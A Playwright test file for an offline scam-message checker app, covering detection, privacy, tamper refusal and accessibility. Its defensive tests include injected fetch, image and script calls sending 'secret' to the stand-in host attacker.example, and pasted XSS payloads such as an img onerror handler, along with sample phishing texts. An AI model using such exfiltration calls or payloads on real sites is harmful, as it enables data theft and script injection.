import AxeBuilder from '@axe-core/playwright'
import { expect, test, type Page } from '@playwright/test'

const SCAM = 'Royal Mail: your package has a £2.99 shipping fee. Pay now at royalmail-fees.example/pay or it will be returned today.'

async function open(page: Page) {
  await page.goto('/')
  await expect(page.getByText('Loading checker…')).toBeHidden()
  await expect(page.getByText(/could not be loaded/)).toBeHidden()
}
async function check(page: Page, message: string) {
  await page.getByLabel('Message').fill(message)
  await page.getByRole('button', { name: 'Check message' }).click()
  await expect(page.getByTestId('result')).toBeVisible()
}

test('flags a scam, names a tactic and gives advice', async ({ page }) => {
  await open(page); await check(page, SCAM)
  await expect(page.getByRole('heading', { name: 'Likely a scam' })).toBeFocused()
  await expect(page.getByText('Pretending to be official')).toBeVisible()
  await expect(page.getByText(/dial 159/)).toBeVisible()
})

test('does not flag an everyday message', async ({ page }) => {
  await open(page); await check(page, 'Running late, order me a pint and I’ll get the next round')
  await expect(page.getByRole('heading', { name: 'No scam signs found' })).toBeVisible()
})

test('flags a “Hi Mum” family scam, the example used in Assessment 001', async ({ page }) => {
  await open(page); await check(page, 'Hi mum, I smashed my phone and I’m using a friend’s. Can you text my new number 07700 900123 as soon as you can? It’s urgent x')
  await expect(page.getByRole('heading', { name: 'Likely a scam' })).toBeVisible()
})

test('asks for a message when the box is empty', async ({ page }) => {
  await open(page); await page.getByRole('button', { name: 'Check message' }).click()
  await expect(page.getByText('Paste a message first.')).toBeVisible()
})

test.describe('threat 1: message leaves the phone', () => {
  test('a check makes no network requests and stores nothing', async ({ page, context }) => {
    await open(page)
    const requests: string[] = []
    page.on('request', (r) => requests.push(r.url()))
    await check(page, SCAM + ' CANARY-7f3a')
    console.log(`requests during check: ${requests.length}`)
    expect(requests).toEqual([])
    expect(await page.evaluate(() => [localStorage.length, sessionStorage.length, document.cookie])).toEqual([0, 0, ''])
    expect(await context.cookies()).toEqual([])
  })

  test('works with the phone offline', async ({ page, context }) => {
    await open(page); await context.setOffline(true); await check(page, SCAM)
    await expect(page.getByRole('heading', { name: 'Likely a scam' })).toBeVisible()
  })

  test('injected code cannot send the message to an attacker', async ({ page }) => {
    await open(page)
    const reached: string[] = []
    await page.route('https://attacker.example/**', (r) => { reached.push(r.request().url()); return r.fulfill({ status: 200, body: 'stolen' }) })
    const blocked = await page.evaluate(async () => {
      const seen: string[] = []
      document.addEventListener('securitypolicyviolation', (e) => seen.push(e.effectiveDirective))
      await fetch('https://attacker.example/?m=secret').catch(() => {})
      new Image().src = 'https://attacker.example/i.png?m=secret'
      const s = document.createElement('script'); s.src = 'https://attacker.example/x.js'; document.head.append(s)
      await new Promise((r) => setTimeout(r, 500))
      return seen
    })
    console.log('blocked by policy:', blocked.join(', '))
    expect(blocked.sort()).toEqual(['connect-src', 'img-src', 'script-src-elem'])
    expect(reached).toEqual([])
  })
})

test('threat 2: a disguised scam is still caught', async ({ page }) => {
  await open(page); await check(page, 'Rоyаl Mаіl: yоur p\u200bа\u200bckаgе hаs а £2.99 shірріng fее. Pаy nоw аt rоyаlmаіl-fees.example/pay оr іt wіll bе rеturnеd tоdаy.')
  await expect(page.getByRole('heading', { name: 'Likely a scam' })).toBeVisible()
})

test('threat 3: the report preview has no personal data', async ({ page }) => {
  await open(page); await check(page, 'Barclays: Jane Doe, a new payee was added. If this was NOT you visit https://jane.secure-barclays.info/07700900123 now')
  await page.getByRole('button', { name: 'See what a report would share' }).click()
  const report = await page.getByTestId('report').textContent()
  expect(report).toContain('secure-barclays.info')
  expect(report).not.toMatch(/jane|07700/i)
})

test('a tampered model is refused', async ({ page }) => {
  await page.route('**/model/model.onnx', async (r) => { const f = await r.fetch(); const b = await f.body(); b[1000] ^= 1; await r.fulfill({ response: f, body: b }) })
  await page.goto('/')
  await expect(page.getByText(/could not be loaded safely/)).toBeVisible()
})

test('pasted HTML is shown as text, not run', async ({ page }) => {
  await open(page); await check(page, `<img src=x onerror="window.hacked=1"> Barclays: verify now at <script>window.hacked=1</script> bad.info`)
  expect(await page.evaluate(() => (window as unknown as { hacked?: number }).hacked)).toBeUndefined()
})

test('no automatic accessibility failures (WCAG 2.2 AA)', async ({ page }) => {
  await open(page)
  const tags = ['wcag2a', 'wcag2aa', 'wcag21a', 'wcag21aa', 'wcag22aa']
  expect((await new AxeBuilder({ page }).withTags(tags).analyze()).violations).toEqual([])
  await check(page, SCAM); await page.getByRole('button', { name: 'See what a report would share' }).click()
  expect((await new AxeBuilder({ page }).withTags(tags).analyze()).violations).toEqual([])
})
